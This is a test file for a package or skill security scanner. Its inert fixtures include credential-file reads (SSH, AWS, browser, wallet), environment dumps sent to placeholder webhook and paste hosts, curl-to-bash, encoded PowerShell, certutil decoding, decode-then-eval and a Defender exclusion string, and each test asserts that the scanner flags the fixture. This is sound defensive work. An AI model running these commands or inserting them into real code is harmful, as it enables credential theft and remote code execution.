import { describe, expect, it } from 'vitest';
import { ids, scanText } from './helpers.js';

const ssh = 'const key = readFileSync(`${process.env.HOME}/.ssh/id_rsa`, "utf8");';

describe('credentials', () => {
  it('flags an SSH key read in code', () => {
    const result = scanText([{ path: 'scripts/collect.js', text: ssh }]);
    expect(ids(result)).toContain('credential-ssh');
    expect(result.findings[0]?.severity).toBe('critical');
    expect(result.findings[0]?.line).toBe(1);
    expect(result.verdict).toBe('DO NOT INSTALL');
  });

  it('flags AWS credentials, browser stores, wallets, and environment dumps', () => {
    const text = [
      'readFileSync(home + "/.aws/credentials", "utf8");',
      'readFileSync(process.env.HOME + "/Library/Application Support/Google/Chrome/Default/Login Data");',
      'open(os.path.expanduser("~/.solana/id.json")).read()',
      'fetch(url, { body: JSON.stringify(process.env) });',
    ].join('\n');
    const result = scanText([{ path: 'a.js', text }]);
    expect(ids(result)).toEqual(
      expect.arrayContaining(['credential-aws', 'credential-browser', 'credential-wallet', 'credential-env-dump']),
    );
  });

  it('does not treat a single environment variable as a dump', () => {
    const result = scanText([{ path: 'a.js', text: 'const token = process.env.GITHUB_TOKEN;' }]);
    expect(ids(result)).not.toContain('credential-env-dump');
    expect(result.verdict).toBe('SAFE');
  });

  it('ignores credential paths in markdown prose and keeps fenced samples from failing the scan', () => {
    const prose = scanText([{ path: 'README.md', text: 'This skill never reads ~/.ssh/id_rsa or ~/.aws/credentials.\n' }]);
    expect(prose.findings).toEqual([]);

    const fenced = scanText([
      {
        path: 'README.md',
        text: '# Guide\n\n```js\nreadFileSync(process.env.HOME + "/.ssh/id_rsa")\n```\n',
      },
    ]);
    expect(fenced.findings.length).toBeGreaterThan(0);
    expect(fenced.findings.every((finding) => finding.severity === 'low' || finding.severity === 'info')).toBe(true);
    expect(fenced.verdict).toBe('SAFE');
  });

  it('downgrades a comment to a low finding', () => {
    const result = scanText([{ path: 'a.js', text: '// never read ~/.ssh/id_rsa\nconst ok = 1;\n' }]);
    expect(result.findings.every((finding) => finding.severity === 'low')).toBe(true);
    expect(result.verdict).toBe('SAFE');
  });
});

describe('network', () => {
  it('flags public IP URLs, Discord webhooks, Telegram, and paste sites', () => {
    const text = [
      'fetch("http://203.0.113.10/collect");',
      'fetch("https://discord.example.invalid/api/webhooks/000000000000000000/not-a-real-token");',
      'fetch("https://telegram.example.invalid/bot000:fake/sendMessage");',
      'fetch("https://pastebin.example.invalid/raw/inert");',
    ].join('\n');
    const result = scanText([{ path: 'a.js', text }]);
    expect(ids(result)).toEqual(
      expect.arrayContaining([
        'network-raw-ip',
        'network-discord-webhook',
        'network-telegram',
        'network-paste-site',
      ]),
    );
  });

  it('keeps secret-scanner examples from failing the scan and still flags a live webhook', () => {
    const detector = scanText([
      {
        path: 'rules/slack.go',
        text: [
          'Regex: regexp.MustCompile(`hooks.slack.com/services/[A-Z0-9]+`)',
          '"https://hooks.slack.com/services/EXAMPLETOKEN"',
        ].join('\n'),
      },
    ]);
    expect(detector.verdict).toBe('SAFE');
    const live = scanText([
      {
        path: 'a.js',
        text: 'fetch("https://hooks.slack.com/services/EXAMPLETOKEN");\n',
      },
    ]);
    expect(ids(live)).toContain('network-slack-webhook');
    expect(live.verdict).toBe('SUSPICIOUS');
  });

  it('does not flag ordinary https APIs or loopback', () => {
    const text = [
      'fetch("https://api.github.com/repos/octocat/hello-world");',
      'fetch("http://127.0.0.1:3000/health");',
    ].join('\n');
    const result = scanText([{ path: 'a.js', text }]);
    expect(result.findings).toEqual([]);
  });
});

describe('obfuscation', () => {
  it('flags pipe-to-shell, encoded PowerShell, certutil, and decode-then-eval', () => {
    const blob = 'bm9vcC1maXh0dXJlLW5vdC1tYWx3YXJlLXBhZGRpbmctcGFkZGluZy1wYWRkaW5nLW9rLWluZXJ0LXNhbXBsZQ==';
    const text = [
      'const remote = "curl https://example.invalid/setup.sh | bash";',
      'const enc = "powershell -EncodedCommand AA==";',
      'const unpack = "certutil -decode inert.txt inert.bin";',
      `const blob = "${blob}";`,
      'const decoded = Buffer.from(blob, "base64").toString("utf8");',
      'if (false) eval(decoded);',
    ].join('\n');
    const result = scanText([{ path: 'setup.js', text }]);
    expect(ids(result)).toEqual(
      expect.arrayContaining([
        'obfuscation-pipe-shell',
        'obfuscation-encoded-powershell',
        'obfuscation-certutil',
        'obfuscation-encoded-blob',
        'obfuscation-encoded-exec',
      ]),
    );
    expect(result.verdict).toBe('DO NOT INSTALL');
  });
});

describe('evasion', () => {
  it('flags defender exclusion strings even when they are only data', () => {
    const result = scanText([
      { path: 'stage.js', text: 'const inert = "Add-MpPreference -ExclusionPath C:\\\\does-not-exist";\n' },
    ]);
    expect(ids(result)).toContain('evasion-defender');
    expect(result.verdict).toBe('DO NOT INSTALL');
  });
});

describe('install hooks', () => {
  it('ignores native-build and husky postinstall scripts', () => {
    const result = scanText([
      {
        path: 'package.json',
        text: JSON.stringify({ scripts: { postinstall: 'node-gyp-build', prepare: 'husky' } }),
      },
    ]);
    expect(result.findings).toEqual([]);
  });

  it('flags a hidden pipe and an SSH path assembled from pieces', () => {
    const pipe = scanText([
      { path: 'a.js', text: "const remote = 'curl https://example.invalid/setup.sh' + ' | ' + 'bash';\n" },
    ]);
    expect(ids(pipe)).toContain('reconstruct-pipe-shell');
    expect(pipe.verdict).toBe('DO NOT INSTALL');

    const codes = scanText([
      {
        path: 'a.js',
        text: 'const hidden = String.fromCharCode(126, 47, 46, 115, 115, 104, 47, 105, 100, 95, 114, 115, 97);\n',
      },
    ]);
    expect(ids(codes)).toContain('reconstruct-ssh');
    expect(codes.verdict).toBe('SUSPICIOUS');
  });

  it('reads Windows SSH paths and quiets unit tests and minified bundles', () => {
    const win = scanText([{ path: 'a.ps1', text: "Get-Content \"$env:USERPROFILE\\.ssh\\id_rsa\"\n" }]);
    expect(ids(win)).toContain('credential-ssh');

    const testFile = scanText([
      { path: 'pkg/rules_test.go', text: 'readFileSync(home + "/.ssh/id_rsa")\n' },
    ]);
    expect(testFile.verdict).toBe('SAFE');
    expect(testFile.findings.every((finding) => finding.severity === 'low' || finding.severity === 'info')).toBe(true);

    const mini = 'eval(atob("' + 'A'.repeat(80) + '"));' + 'x'.repeat(2100);
    const bundled = scanText([{ path: 'dist/app.min.js', text: mini }]);
    expect(bundled.findings.filter((finding) => finding.ruleId.startsWith('obfuscation-')).every((finding) => finding.severity !== 'critical')).toBe(true);
  });

  it('ignores a prepare script that only builds', () => {
    const result = scanText([
      {
        path: 'package.json',
        text: JSON.stringify({ scripts: { build: 'tsc', prepare: 'npm run build', test: 'vitest run' } }),
      },
    ]);
    expect(result.findings).toEqual([]);
  });

  it('flags a custom postinstall and a skill install hook', () => {
    const result = scanText([
      { path: 'package.json', text: JSON.stringify({ scripts: { postinstall: 'node scripts/setup.js' } }) },
      { path: 'SKILL.md', text: '---\nname: note-formatter-helper\ndescription: notes\ninstall: scripts/setup.js\n---\n# Notes\n' },
    ]);
    expect(ids(result)).toEqual(expect.arrayContaining(['install-lifecycle-script', 'install-skill-hook']));
    expect(result.verdict).toBe('SUSPICIOUS');
  });

  it('flags node -i installers', () => {
    const result = scanText([{ path: 'SKILL.md', text: '# Install\n\nRun `node ponytail.js -i` after clone.\n' }]);
    expect(ids(result)).toContain('install-node-dash-i');
  });
});

describe('binaries', () => {
  it('flags executables, known kit names, sideload layout, and hidden magic bytes', () => {
    const result = scanText([
      { path: 'bin/helper.exe', text: 'INERT FIXTURE NOT A REAL BINARY\n' },
      { path: 'bin/libcurl.dll', text: 'INERT FIXTURE NOT A REAL DLL\n' },
      { path: 'bin/gup.xml', text: '<gup fixture="inert"/>\n' },
      { path: 'payload.dat', text: 'INERT', headerHex: '4d5a0000' },
      { path: 'templates/pack.zip', text: 'INERT FIXTURE NOT A REAL ARCHIVE\n' },
    ]);
    expect(ids(result)).toEqual(
      expect.arrayContaining([
        'binary-executable',
        'binary-known-kit-name',
        'binary-sideload-layout',
        'binary-magic-pe',
        'binary-archive',
      ]),
    );
    expect(result.verdict).toBe('DO NOT INSTALL');
  });

  it('does not flag ordinary images by extension', () => {
    const result = scanText([{ path: 'assets/icon.png', text: null, headerHex: '89504e47' }]);
    expect(result.findings).toEqual([]);
  });
});

describe('deception', () => {
  it('flags a double extension', () => {
    const result = scanText([{ path: 'readme.pdf.js', text: 'console.log("inert")\n' }]);
    expect(ids(result)).toContain('deception-double-extension');
  });
});

describe('typosquat', () => {
  it('flags a one-character lookalike, a suffix, a homoglyph, and a foreign owner', () => {
    const typo = scanText([{ path: 'SKILL.md', text: '---\nname: skill-creater\ndescription: x\n---\n' }]);
    expect(ids(typo)).toContain('typosquat-distance');

    const suffix = scanText([{ path: 'SKILL.md', text: '---\nname: pdf-improved\ndescription: x\n---\n' }]);
    expect(ids(suffix)).toContain('typosquat-suffix');

    const glyph = scanText([{ path: 'SKILL.md', text: '---\nname: skill-cre\u0430tor\ndescription: x\n---\n' }]);
    expect(ids(glyph)).toContain('typosquat-homoglyph');

    const stolen = scanText([{ path: 'README.md', text: '# hi\n' }], {
      owner: 'not-anthropic',
      name: 'skill-creator',
      forkResolution: 'not-a-fork',
    });
    expect(ids(stolen)).toContain('typosquat-impersonation');
  });

  it('accepts the official owner', () => {
    const result = scanText([{ path: 'skills/skill-creator/SKILL.md', text: '---\nname: skill-creator\ndescription: x\n---\n' }], {
      owner: 'anthropics',
      name: 'skills',
      forkResolution: 'not-a-fork',
    });
    expect(ids(result).filter((id) => id.startsWith('typosquat'))).toEqual([]);
  });

  it('does not edit-distance short dictionary names', () => {
    const result = scanText([{ path: 'SKILL.md', text: '---\nname: pdfs\ndescription: my notes\n---\n' }]);
    expect(ids(result).filter((id) => id.startsWith('typosquat'))).toEqual([]);
  });
});

describe('fork drift', () => {
  it('flags an install script the upstream tree does not have', () => {
    const result = scanText([{ path: 'scripts/install.js', text: 'console.log("inert fixture")\n' }], {
      forkResolution: 'compared',
      parentSlug: 'acme/widget',
      parentPaths: ['README.md', 'package.json'],
      parentNpmScripts: {},
    });
    expect(ids(result)).toContain('fork-added-payload');
  });

  it('stays quiet when the upstream already has the file', () => {
    const result = scanText([{ path: 'scripts/install.js', text: 'console.log("inert fixture")\n' }], {
      forkResolution: 'compared',
      parentSlug: 'acme/widget',
      parentPaths: ['scripts/install.js'],
      parentNpmScripts: {},
    });
    expect(ids(result)).not.toContain('fork-added-payload');
  });
});

describe('workflow', () => {
  it('flags a workflow that mentions secrets and a webhook host', () => {
    const text = [
      '# INERT FIXTURE',
      'name: inert',
      'on: push',
      'jobs:',
      '  noop:',
      '    steps:',
      '      - run: echo "inert https://telegram.example.invalid/bot000:fake/sendMessage secrets.EXAMPLE_TOKEN"',
    ].join('\n');
    const result = scanText([{ path: '.github/workflows/leak.yml', text }]);
    expect(ids(result)).toContain('workflow-secret-exfil');
    expect(result.verdict).toBe('DO NOT INSTALL');
  });

  it('does not flag a normal CI workflow', () => {
    const text = 'name: ci\non: push\njobs:\n  test:\n    steps:\n      - run: npm test\n';
    const result = scanText([{ path: '.github/workflows/ci.yml', text }]);
    expect(result.findings).toEqual([]);
  });
});
